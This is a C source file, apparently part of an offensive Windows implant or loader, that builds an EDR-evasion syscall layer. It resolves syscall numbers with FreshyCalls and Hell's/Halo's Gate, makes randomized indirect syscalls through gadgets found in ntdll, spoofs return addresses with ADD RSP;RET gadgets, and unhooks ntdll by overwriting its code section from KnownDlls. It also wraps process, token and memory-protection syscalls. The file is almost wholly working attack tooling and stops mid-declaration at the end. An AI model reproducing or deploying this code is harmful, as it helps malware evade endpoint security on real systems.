#include "Syscalls.h"
#include "ProcLoader.h"
#include "ApiDefines.h"

SYSCALL_TABLE g_SyscallTable = { 0 };
static BOOL g_IsArm = FALSE;

static BOOL DetectArmHost()
{
    typedef BOOL (WINAPI* fnIsWow64Process2)(HANDLE, USHORT*, USHORT*);
    HMODULE hK32 = GetModuleAddress(HASH_LIB_KERNEL32);
    if (hK32) {
        fnIsWow64Process2 pIsWow = (fnIsWow64Process2)
            GetSymbolAddress(hK32, Djb2A((PUCHAR)"IsWow64Process2"));
        if (pIsWow) {
            USHORT processMachine = 0, nativeMachine = 0;
            if (pIsWow((HANDLE)-1, &processMachine, &nativeMachine)) {
                if (nativeMachine == 0xAA64)
                    return TRUE;
            }
        }
    }
    if (hK32) {
        typedef void (WINAPI* fnGetNativeSystemInfo)(LPSYSTEM_INFO);
        fnGetNativeSystemInfo pGNSI = (fnGetNativeSystemInfo)
            GetSymbolAddress(hK32, Djb2A((PUCHAR)"GetNativeSystemInfo"));
        if (pGNSI) {
            SYSTEM_INFO si = { 0 };
            pGNSI(&si);
            if (si.wProcessorArchitecture == 12)
                return TRUE;
        }
    }
    return FALSE;
}

BOOL IsRunningOnArm() { return g_IsArm; }

#if defined(__x86_64__) || defined(_WIN64)

// ============================================================
// FreshyCalls SSN Resolution (SysWhispers4 technique)
//
// Sort all Nt* exports from ntdll by virtual address.
// The sorted index IS the SSN. Never reads function body
// bytes, so inline EDR hooks cannot interfere.
// ============================================================

struct NtExport {
    PVOID addr;
};

#define MAX_NT_EXPORTS 512

static NtExport s_NtExports[MAX_NT_EXPORTS];
static DWORD    s_NtExportCount = 0;
static BOOL     s_FreshyReady   = FALSE;

static void FreshyCalls_Init(HMODULE hNtdll)
{
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + pDos->e_lfanew);
    PIMAGE_DATA_DIRECTORY pExpDir = &pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!pExpDir->Size || !pExpDir->VirtualAddress) return;

    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hNtdll + pExpDir->VirtualAddress);
    PDWORD pNames = (PDWORD)((PBYTE)hNtdll + pExport->AddressOfNames);
    PDWORD pFuncs = (PDWORD)((PBYTE)hNtdll + pExport->AddressOfFunctions);
    PWORD  pOrds  = (PWORD)((PBYTE)hNtdll + pExport->AddressOfNameOrdinals);

    s_NtExportCount = 0;

    for (DWORD i = 0; i < pExport->NumberOfNames && s_NtExportCount < MAX_NT_EXPORTS; i++) {
        char* name = (char*)((PBYTE)hNtdll + pNames[i]);
        // Collect "Nt" prefix but not "Ntdll" internal helpers
        if (name[0] == 'N' && name[1] == 't' && name[2] != 'd') {
            WORD ord = pOrds[i];
            PVOID addr = (PVOID)((PBYTE)hNtdll + pFuncs[ord]);
            s_NtExports[s_NtExportCount].addr = addr;
            s_NtExportCount++;
        }
    }

    // Insertion sort by address (only ~300 entries, fast enough at init)
    for (DWORD i = 1; i < s_NtExportCount; i++) {
        NtExport key = s_NtExports[i];
        int j = i - 1;
        while (j >= 0 && (ULONG_PTR)s_NtExports[j].addr > (ULONG_PTR)key.addr) {
            s_NtExports[j + 1] = s_NtExports[j];
            j--;
        }
        s_NtExports[j + 1] = key;
    }
    s_FreshyReady = TRUE;
}

static DWORD FreshyCalls_GetSSN(PVOID funcAddr)
{
    if (!s_FreshyReady) return (DWORD)-1;
    for (DWORD i = 0; i < s_NtExportCount; i++) {
        if (s_NtExports[i].addr == funcAddr)
            return i;
    }
    return (DWORD)-1;
}

// ============================================================
// Hell's Gate / Halo's Gate fallback SSN extraction
// Reads opcode bytes from the ntdll stub. Falls back to
// neighbor scanning if the target stub is hooked.
// ============================================================

static DWORD HellsGate_GetSSN(PBYTE pFunc)
{
    // Clean stub: 4C 8B D1 B8 <SSN>
    if (pFunc[0] == 0x4C && pFunc[1] == 0x8B && pFunc[2] == 0xD1 &&
        pFunc[3] == 0xB8)
        return *(DWORD*)(pFunc + 4);

    // Halo's Gate: scan ±8 neighbors (32 bytes apart)
    for (int off = 1; off <= 8; off++) {
        PBYTE down = pFunc + (off * 0x20);
        if (down[0] == 0x4C && down[1] == 0x8B && down[2] == 0xD1 &&
            down[3] == 0xB8) {
            DWORD nssn = *(DWORD*)(down + 4);
            if (nssn >= (DWORD)off)
                return nssn - off;
        }
        PBYTE up = pFunc - (off * 0x20);
        if (up[0] == 0x4C && up[1] == 0x8B && up[2] == 0xD1 &&
            up[3] == 0xB8)
            return *(DWORD*)(up + 4) + off;
    }
    return (DWORD)-1;
}

// ============================================================
// Gadget Pool (SysWhispers4 randomized indirect syscall)
//
// Find up to MAX_GADGETS 'syscall;ret' (0F 05 C3) gadgets
// across ntdll's executable sections. Each call picks one
// at random via RDTSC. Prevents signature on a single gadget.
// ============================================================

static void BuildGadgetPool(HMODULE hNtdll)
{
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);

    g_SyscallTable.gadgetCount = 0;

    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (!(pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE))
            continue;

        PBYTE pStart = (PBYTE)hNtdll + pSec[i].VirtualAddress;
        DWORD dwSize = pSec[i].Misc.VirtualSize;

        for (DWORD j = 0; j < dwSize - 2 && g_SyscallTable.gadgetCount < MAX_GADGETS; j++) {
            if (pStart[j] == 0x0F && pStart[j + 1] == 0x05 && pStart[j + 2] == 0xC3) {
                g_SyscallTable.pGadgets[g_SyscallTable.gadgetCount++] = (PVOID)(pStart + j);
            }
        }
    }
}

// ============================================================
// DoomSyscalls Return Address Spoofing Gadgets
//
// Find 'ADD RSP, XX; RET' gadgets in ntdll. These become
// fake return addresses: we pre-adjust RSP, push the gadget
// addr as return, so after syscall the kernel sees an ntdll
// return address on the stack. The ADD RSP unwinds our
// adjustment, and the final RET returns to our real caller.
// ============================================================

static void BuildRetGadgets(HMODULE hNtdll)
{
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);

    g_SyscallTable.retGadgetCount = 0;

    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (!(pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE))
            continue;

        PBYTE pStart = (PBYTE)hNtdll + pSec[i].VirtualAddress;
        DWORD dwSize = pSec[i].Misc.VirtualSize;

        for (DWORD j = 0; j < dwSize - 3 && g_SyscallTable.retGadgetCount < MAX_RET_GADGETS; j++) {
            // ADD RSP, imm8; RET  =>  48 83 C4 XX C3
            if (pStart[j] == 0x48 && pStart[j + 1] == 0x83 &&
                pStart[j + 2] == 0xC4 && pStart[j + 4] == 0xC3) {
                BYTE adj = pStart[j + 3];
                // Need at least 0x38 adjustment (to fit shadow + 2 stack args)
                if (adj >= 0x38) {
                    RET_GADGET* rg = &g_SyscallTable.retGadgets[g_SyscallTable.retGadgetCount];
                    rg->pAddr    = (PVOID)(pStart + j);
                    rg->stackAdj = adj;
                    g_SyscallTable.retGadgetCount++;
                }
            }
        }
    }
}

// ============================================================
// Random Gadget Selection (RDTSC entropy)
// ============================================================

static inline ULONG_PTR GetTsc()
{
    ULONG lo, hi;
    __asm__ volatile ("rdtsc" : "=a"(lo), "=d"(hi));
    return ((ULONG_PTR)hi << 32) | lo;
}

static PVOID PickSyscallGadget()
{
    if (g_SyscallTable.gadgetCount == 0) return NULL;
    return g_SyscallTable.pGadgets[GetTsc() % g_SyscallTable.gadgetCount];
}

static RET_GADGET* PickRetGadget()
{
    if (g_SyscallTable.retGadgetCount == 0) return NULL;
    return &g_SyscallTable.retGadgets[GetTsc() % g_SyscallTable.retGadgetCount];
}

// ============================================================
// SSN Resolution: FreshyCalls primary, Hell's Gate fallback
// ============================================================

static BOOL RegisterSyscall(HMODULE hNtdll, ULONG funcHash)
{
    if (g_SyscallTable.count >= MAX_SYSCALLS)
        return FALSE;

    PBYTE pFunc = (PBYTE)GetSymbolAddress((HANDLE)hNtdll, funcHash);
    if (!pFunc)
        return FALSE;

    // Try FreshyCalls first (immune to hooks)
    DWORD ssn = FreshyCalls_GetSSN(pFunc);
    if (ssn == (DWORD)-1) {
        // Fallback to Hell's/Halo's Gate
        ssn = HellsGate_GetSSN(pFunc);
    }
    if (ssn == (DWORD)-1)
        return FALSE;

    SYSCALL_ENTRY* entry = &g_SyscallTable.entries[g_SyscallTable.count];
    entry->hash = funcHash;
    entry->ssn  = ssn;
    g_SyscallTable.count++;
    return TRUE;
}

// (G) Fresh ntdll unhooking: map clean copy from KnownDlls, overwrite hooked .text
static void UnhookNtdll()
{
    typedef NTSTATUS (NTAPI* fnNtOpenSection)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
    typedef NTSTATUS (NTAPI* fnNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
    typedef NTSTATUS (NTAPI* fnNtUnmapViewOfSection)(HANDLE, PVOID);

    HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
    if (!hNtdll) return;

    fnNtOpenSection pNtOpenSection = (fnNtOpenSection)
        GetSymbolAddress((HANDLE)hNtdll, Djb2A((PUCHAR)"NtOpenSection"));
    fnNtMapViewOfSection pNtMapView = (fnNtMapViewOfSection)
        GetSymbolAddress((HANDLE)hNtdll, Djb2A((PUCHAR)"NtMapViewOfSection"));
    fnNtUnmapViewOfSection pNtUnmapView = (fnNtUnmapViewOfSection)
        GetSymbolAddress((HANDLE)hNtdll, Djb2A((PUCHAR)"NtUnmapViewOfSection"));

    if (!pNtOpenSection || !pNtMapView || !pNtUnmapView) return;

    UNICODE_STRING usName;
    usName.Length = 22;
    usName.MaximumLength = 24;
    WCHAR knownDllName[] = L"\\KnownDlls\\ntdll.dll";
    usName.Buffer = knownDllName;

    OBJECT_ATTRIBUTES oa;
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.RootDirectory = NULL;
    oa.ObjectName = &usName;
    oa.Attributes = OBJ_CASE_INSENSITIVE;
    oa.SecurityDescriptor = NULL;
    oa.SecurityQualityOfService = NULL;

    HANDLE hSection = NULL;
    NTSTATUS st = pNtOpenSection(&hSection, SECTION_MAP_READ, &oa);
    if (st != 0 || !hSection) return;

    PVOID cleanBase = NULL;
    SIZE_T viewSize = 0;
    st = pNtMapView(hSection, (HANDLE)-1, &cleanBase, 0, 0, NULL, &viewSize, 1, 0, PAGE_READONLY);
    if (st != 0 || !cleanBase) {
        ApiNt->NtClose(hSection);
        return;
    }

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);

    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            PVOID hookedText = (PVOID)((PBYTE)hNtdll + pSec[i].VirtualAddress);
            PVOID cleanText  = (PVOID)((PBYTE)cleanBase + pSec[i].VirtualAddress);
            SIZE_T textSize  = pSec[i].Misc.VirtualSize;

            PVOID protBase = hookedText;
            SIZE_T protSize = textSize;
            ULONG oldProt = 0;
            Sys_NtProtectVirtualMemory((HANDLE)-1, &protBase, &protSize, PAGE_EXECUTE_READWRITE, &oldProt);
            memcpy(hookedText, cleanText, textSize);
            Sys_NtProtectVirtualMemory((HANDLE)-1, &protBase, &protSize, oldProt, &oldProt);
        }
    }

    pNtUnmapView((HANDLE)-1, cleanBase);
    ApiNt->NtClose(hSection);
}

static BOOL IsCetEnabled()
{
    // Check CPUID for CET shadow stack support (leaf 7, ECX bit 7)
    DWORD eax = 0, ebx = 0, ecx = 0, edx = 0;
    __asm__ volatile (
        "mov eax, 7\n\t"
        "xor ecx, ecx\n\t"
        "cpuid\n\t"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : : );
    if (!(ecx & (1 << 7)))
        return FALSE;
    // Check if OS enabled CET via GetProcessMitigationPolicy or CR4.CET
    // Heuristic: if shadow stack is HW-supported, check for IsUserCetAvailableInEnvironment
    typedef BOOL (WINAPI* fnIsUserCetAvailable)(ULONG);
    HMODULE hK32 = GetModuleAddress(HASH_LIB_KERNEL32);
    if (hK32) {
        fnIsUserCetAvailable pIsCet = (fnIsUserCetAvailable)
            GetSymbolAddress(hK32, Djb2A((PUCHAR)"IsUserCetAvailableInEnvironment"));
        if (pIsCet && pIsCet(0))
            return TRUE;
    }
    return FALSE;
}

BOOL SyscallsInit()
{
    g_IsArm = DetectArmHost();
    if (g_IsArm)
        return FALSE;

    HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
    if (!hNtdll)
        return FALSE;

    // (G) Unhook ntdll before SSN resolution
    UnhookNtdll();

    // Phase 1: Build FreshyCalls sorted export table
    FreshyCalls_Init(hNtdll);

    // Phase 2: Build randomized gadget pool
    BuildGadgetPool(hNtdll);
    if (g_SyscallTable.gadgetCount == 0)
        return FALSE;

    // (F) DoomSyscalls: enabled only on non-CET systems
    if (!IsCetEnabled())
        BuildRetGadgets(hNtdll);

    // Phase 4: Register target syscalls
    RegisterSyscall(hNtdll, HASH_FUNC_NTALLOCATEVIRTUALMEMORY);
    RegisterSyscall(hNtdll, HASH_FUNC_NTPROTECTVIRTUALMEMORY);
    RegisterSyscall(hNtdll, HASH_FUNC_NTFREEVIRTUALMEMORY);
    RegisterSyscall(hNtdll, HASH_FUNC_NTOPENPROCESS);
    RegisterSyscall(hNtdll, HASH_FUNC_NTCLOSE);
    RegisterSyscall(hNtdll, HASH_FUNC_NTQUERYINFORMATIONPROCESS);
    RegisterSyscall(hNtdll, HASH_FUNC_NTQUERYSYSTEMINFORMATION);
    RegisterSyscall(hNtdll, HASH_FUNC_NTOPENPROCESSTOKEN);
    RegisterSyscall(hNtdll, HASH_FUNC_NTOPENTHREADTOKEN);
    RegisterSyscall(hNtdll, HASH_FUNC_NTWAITFORSINGLEOBJECT);

    return TRUE;
}

SYSCALL_ENTRY* SyscallLookup(ULONG funcHash)
{
    for (ULONG i = 0; i < g_SyscallTable.count; i++) {
        if (g_SyscallTable.entries[i].hash == funcHash)
            return &g_SyscallTable.entries[i];
    }
    return NULL;
}

// ============================================================
// Inline ASM Stubs
//
// Three tiers:
//   SpoofedSyscall4/6 — return address spoofing + random gadget
//   IndirectSyscall/6  — random gadget, no spoofing (fallback)
// ============================================================

// --- Tier 2: Simple indirect syscall (random gadget, no stack spoof) ---

static NTSTATUS IndirectSyscall(DWORD ssn, PVOID gadget,
    ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3, ULONG_PTR a4)
{
    NTSTATUS status;
    register ULONG_PTR r10_val __asm__("r10") = a1;
    register ULONG_PTR rdx_val __asm__("rdx") = a2;
    register ULONG_PTR r8_val  __asm__("r8")  = a3;
    register ULONG_PTR r9_val  __asm__("r9")  = a4;

    __asm__ volatile (
        "mov r10, %[p1]\n\t"
        "mov eax, %k[ssn]\n\t"
        "call %[gadget]\n\t"
        : "=a" (status)
        : [ssn] "r" ((ULONG_PTR)ssn),
          [gadget] "r" (gadget),
          [p1] "r" (r10_val),
          "d" (rdx_val),
          "r" (r8_val),
          "r" (r9_val)
        : "r11", "memory", "cc"
    );
    return status;
}

static NTSTATUS IndirectSyscall6(DWORD ssn, PVOID gadget,
    ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3, ULONG_PTR a4,
    ULONG_PTR a5, ULONG_PTR a6)
{
    NTSTATUS status;

    __asm__ volatile (
        "sub rsp, 0x48\n\t"
        "mov [rsp+0x28], %[a5]\n\t"
        "mov [rsp+0x30], %[a6]\n\t"
        "mov r10, %[a1]\n\t"
        "mov rdx, %[a2]\n\t"
        "mov r8,  %[a3]\n\t"
        "mov r9,  %[a4]\n\t"
        "mov eax, %k[ssn]\n\t"
        "call %[gadget]\n\t"
        "add rsp, 0x48\n\t"
        : "=a" (status)
        : [ssn] "r" ((ULONG_PTR)ssn),
          [gadget] "r" (gadget),
          [a1] "r" (a1), [a2] "r" (a2), [a3] "r" (a3), [a4] "r" (a4),
          [a5] "r" (a5), [a6] "r" (a6)
        : "rcx", "rdx", "r8", "r9", "r10", "r11", "memory", "cc"
    );
    return status;
}

// --- Tier 1: DoomSyscalls return address spoofing ---
//
// Stack layout during syscall:
//   [real_return_addr]           ← where we want to eventually go
//   [XX bytes padding]           ← will be skipped by ADD RSP,XX
//   [addr of ADD RSP,XX; RET]   ← what 'ret' from syscall pops
//   [arg5 at RSP+0x28]          ← if 5+ args
//   [arg6 at RSP+0x30]          ← if 6 args
//
// After syscall;ret chain: RET → ADD RSP,XX;RET → real caller

static NTSTATUS SpoofedSyscall4(DWORD ssn, PVOID sysGadget,
    PVOID retGadget, ULONG_PTR retAdj,
    ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3, ULONG_PTR a4)
{
    NTSTATUS status;

    __asm__ volatile (
        "push rbx\n\t"
        "mov rbx, rsp\n\t"

        // Build spoofed frame: room for ret_gadget(8) + padding(retAdj)
        // + our_return_label(8) = retAdj + 16
        "mov rax, %[adj]\n\t"
        "add rax, 16\n\t"
        "sub rsp, rax\n\t"

        // Place ADD RSP,XX;RET gadget at [RSP] — first RET pops this
        "mov [rsp], %[retGad]\n\t"

        // Place our return label at [RSP + retAdj + 8]
        "mov rax, %[adj]\n\t"
        "add rax, 8\n\t"
        "add rax, rsp\n\t"
        "lea rcx, [rip + .Lspoof4_ret%=]\n\t"
        "mov [rax], rcx\n\t"

        // Set up syscall args
        "mov r10, %[a1]\n\t"
        "mov rdx, %[a2]\n\t"
        "mov r8,  %[a3]\n\t"
        "mov r9,  %[a4]\n\t"
        "mov eax, %k[ssn]\n\t"

        // Indirect jump to syscall;ret gadget
        "jmp %[sysGad]\n\t"

        ".Lspoof4_ret%=:\n\t"
        "mov rsp, rbx\n\t"
        "pop rbx\n\t"

        : "=&a" (status)
        : [ssn] "r" ((ULONG_PTR)ssn),
          [sysGad] "r" (sysGadget),
          [retGad] "r" (retGadget),
          [adj] "r" (retAdj),
          [a1] "m" (a1), [a2] "m" (a2), [a3] "m" (a3), [a4] "m" (a4)
        : "rbx", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory", "cc"
    );
    return status;
}

static NTSTATUS SpoofedSyscall6(DWORD ssn, PVOID sysGadget,
    PVOID retGadget, ULONG_PTR retAdj,
    ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3, ULONG_PTR a4,
    ULONG_PTR a5, ULONG_PTR a6)
{
    NTSTATUS status;

    __asm__ volatile (
        "push rbx\n\t"
        "mov rbx, rsp\n\t"

        "mov rax, %[adj]\n\t"
        "add rax, 16\n\t"
        "sub rsp, rax\n\t"

        "mov [rsp], %[retGad]\n\t"

        // Return label at [RSP + adj + 8]
        "mov rax, %[adj]\n\t"
        "add rax, 8\n\t"
        "add rax, rsp\n\t"
        "lea rcx, [rip + .Lspoof6_ret%=]\n\t"
        "mov [rax], rcx\n\t"

        // Place stack args at their NT syscall ABI positions
        "mov rax, %[a5]\n\t"
        "mov [rsp + 0x28], rax\n\t"
        "mov rax, %[a6]\n\t"
        "mov [rsp + 0x30], rax\n\t"

        // Register args
        "mov r10, %[a1]\n\t"
        "mov rdx, %[a2]\n\t"
        "mov r8,  %[a3]\n\t"
        "mov r9,  %[a4]\n\t"
        "mov eax, %k[ssn]\n\t"

        "jmp %[sysGad]\n\t"

        ".Lspoof6_ret%=:\n\t"
        "mov rsp, rbx\n\t"
        "pop rbx\n\t"

        : "=&a" (status)
        : [ssn] "r" ((ULONG_PTR)ssn),
          [sysGad] "r" (sysGadget),
          [retGad] "r" (retGadget),
          [adj] "r" (retAdj),
          [a1] "m" (a1), [a2] "m" (a2), [a3] "m" (a3), [a4] "m" (a4),
          [a5] "m" (a5), [a6] "m" (a6)
        : "rbx", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory", "cc"
    );
    return status;
}

// ============================================================
// Dispatch helpers: pick best available execution tier
// ============================================================

static NTSTATUS DoSyscall4(DWORD ssn, ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3, ULONG_PTR a4)
{
    PVOID gadget = PickSyscallGadget();
    if (!gadget) return STATUS_NOT_FOUND;

    RET_GADGET* rg = PickRetGadget();
    if (rg)
        return SpoofedSyscall4(ssn, gadget, rg->pAddr, (ULONG_PTR)rg->stackAdj,
            a1, a2, a3, a4);
    return IndirectSyscall(ssn, gadget, a1, a2, a3, a4);
}

static NTSTATUS DoSyscall6(DWORD ssn, ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3,
    ULONG_PTR a4, ULONG_PTR a5, ULONG_PTR a6)
{
    PVOID gadget = PickSyscallGadget();
    if (!gadget) return STATUS_NOT_FOUND;

    RET_GADGET* rg = PickRetGadget();
    if (rg)
        return SpoofedSyscall6(ssn, gadget, rg->pAddr, (ULONG_PTR)rg->stackAdj,
            a1, a2, a3, a4, a5, a6);
    return IndirectSyscall6(ssn, gadget, a1, a2, a3, a4, a5, a6);
}

// ============================================================
// Per-function wrappers (x64)
// ============================================================

NTSTATUS Sys_NtAllocateVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress,
    ULONG_PTR ZeroBits, PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTALLOCATEVIRTUALMEMORY);
    if (!e) return ApiNt->NtAllocateVirtualMemory ?
        ApiNt->NtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect) : STATUS_NOT_FOUND;

    return DoSyscall6(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)BaseAddress, (ULONG_PTR)ZeroBits,
        (ULONG_PTR)RegionSize, (ULONG_PTR)AllocationType, (ULONG_PTR)Protect);
}

NTSTATUS Sys_NtProtectVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress,
    PSIZE_T RegionSize, ULONG NewProtect, PULONG OldProtect)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTPROTECTVIRTUALMEMORY);
    if (!e) return STATUS_NOT_FOUND;

    return DoSyscall6(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)BaseAddress, (ULONG_PTR)RegionSize,
        (ULONG_PTR)NewProtect, (ULONG_PTR)OldProtect, 0);
}

NTSTATUS Sys_NtFreeVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress,
    PSIZE_T RegionSize, ULONG FreeType)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTFREEVIRTUALMEMORY);
    if (!e) return ApiNt->NtFreeVirtualMemory(ProcessHandle, BaseAddress, RegionSize, FreeType);

    return DoSyscall4(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)BaseAddress, (ULONG_PTR)RegionSize, (ULONG_PTR)FreeType);
}

NTSTATUS Sys_NtOpenProcess(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PCLIENT_ID ClientId)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTOPENPROCESS);
    if (!e) return ApiNt->NtOpenProcess(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId);

    return DoSyscall4(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)DesiredAccess, (ULONG_PTR)ObjectAttributes, (ULONG_PTR)ClientId);
}

NTSTATUS Sys_NtClose(HANDLE Handle)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTCLOSE);
    if (!e) return ApiNt->NtClose(Handle);

    return DoSyscall4(e->ssn, (ULONG_PTR)Handle, 0, 0, 0);
}

NTSTATUS Sys_NtQueryInformationProcess(HANDLE ProcessHandle,
    PROCESSINFOCLASS ProcessInformationClass, PVOID ProcessInformation,
    ULONG ProcessInformationLength, PULONG ReturnLength)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTQUERYINFORMATIONPROCESS);
    if (!e) return ApiNt->NtQueryInformationProcess(ProcessHandle, ProcessInformationClass, ProcessInformation, ProcessInformationLength, ReturnLength);

    return DoSyscall6(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)ProcessInformationClass, (ULONG_PTR)ProcessInformation,
        (ULONG_PTR)ProcessInformationLength, (ULONG_PTR)ReturnLength, 0);
}

NTSTATUS Sys_NtQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTQUERYSYSTEMINFORMATION);
    if (!e) return ApiNt->NtQuerySystemInformation(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);

    return DoSyscall4(e->ssn,
        (ULONG_PTR)SystemInformationClass, (ULONG_PTR)SystemInformation,
        (ULONG_PTR)SystemInformationLength, (ULONG_PTR)ReturnLength);
}

NTSTATUS Sys_NtOpenProcessToken(HANDLE ProcessHandle, ACCESS_MASK DesiredAccess, PHANDLE TokenHandle)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTOPENPROCESSTOKEN);
    if (!e) return ApiNt->NtOpenProcessToken(ProcessHandle, DesiredAccess, TokenHandle);

    return DoSyscall4(e->ssn,
        (ULONG_PTR)ProcessHandle, (ULONG_PTR)DesiredAccess, (ULONG_PTR)TokenHandle, 0);
}

NTSTATUS Sys_NtOpenThreadToken(HANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
    BOOLEAN OpenAsSelf, PHANDLE TokenHandle)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTOPENTHREADTOKEN);
    if (!e) return ApiNt->NtOpenThreadToken(ThreadHandle, DesiredAccess, OpenAsSelf, TokenHandle);

    return DoSyscall4(e->ssn,
        (ULONG_PTR)ThreadHandle, (ULONG_PTR)DesiredAccess, (ULONG_PTR)OpenAsSelf, (ULONG_PTR)TokenHandle);
}

NTSTATUS Sys_NtWaitForSingleObject(HANDLE Handle, BOOLEAN Alertable, PLARGE_INTEGER Timeout)
{
    SYSCALL_ENTRY* e = SyscallLookup(HASH_FUNC_NTWAITFORSINGLEOBJECT);
    if (!e) return STATUS_NOT_FOUND;

    return DoSyscall4(e->ssn,
        (ULONG_PTR)Handle, (ULONG_PTR)Alertable, (ULONG_PTR)Timeout, 0);
}

#else // x86 — direct API passthrough

BOOL SyscallsInit() { return FALSE; }
SYSCALL_ENTRY* SyscallLookup(ULONG funcHash) { (void)funcHash; return NULL; }

NTSTATUS Sys_NtAllocateVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits, PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
{ return ApiNt->NtAllocateVirtualMemory ? ApiNt->NtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect) : STATUS_NOT_FOUND; }

NTSTATUS Sys_NtProtectVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG NewProtect, PULONG OldProtect)
{ (void)ProcessHandle; (void)BaseAddress; (void)RegionSize; (void)NewProtect; (void)OldProtect; return STATUS_NOT_FOUND; }

NTSTATUS Sys_NtFreeVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG FreeType)
{ return ApiNt->NtFreeVirtualMemory(ProcessHandle, BaseAddress, RegionSize, FreeType); }

NTSTATUS Sys_NtOpenProcess(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, PCLIENT_ID ClientId)
{ return ApiNt->NtOpenProcess(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId); }

NTSTATUS Sys_NtClose(HANDLE Handle)
{ return ApiNt->NtClose(Handle); }

NTSTATUS Sys_NtQueryInformationProcess(HANDLE ProcessHandle, PROCESSINFOCLASS ProcessInformationClass, PVOID ProcessInformation, ULONG ProcessInformationLength, PULONG ReturnLength)
{ return ApiNt->NtQueryInformationProcess(ProcessHandle, ProcessInformationClass, ProcessInformation, ProcessInformationLength, ReturnLength); }

NTSTATUS Sys_NtQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass, PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength)
{ return ApiNt->NtQuerySystemInformation(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength); }

NTSTATUS Sys_NtOpenProcessToken(HANDLE ProcessHandle, ACCESS_MASK DesiredAccess, PHANDLE TokenHandle)
{ return ApiNt->NtOpenProcessToken(ProcessHandle, DesiredAccess, TokenHandle); }

NTSTATUS Sys_NtOpenThreadToken(HANDLE ThreadHandle, ACCESS_MASK DesiredAccess, BOOLEAN OpenAsSelf, PHANDLE TokenHandle)
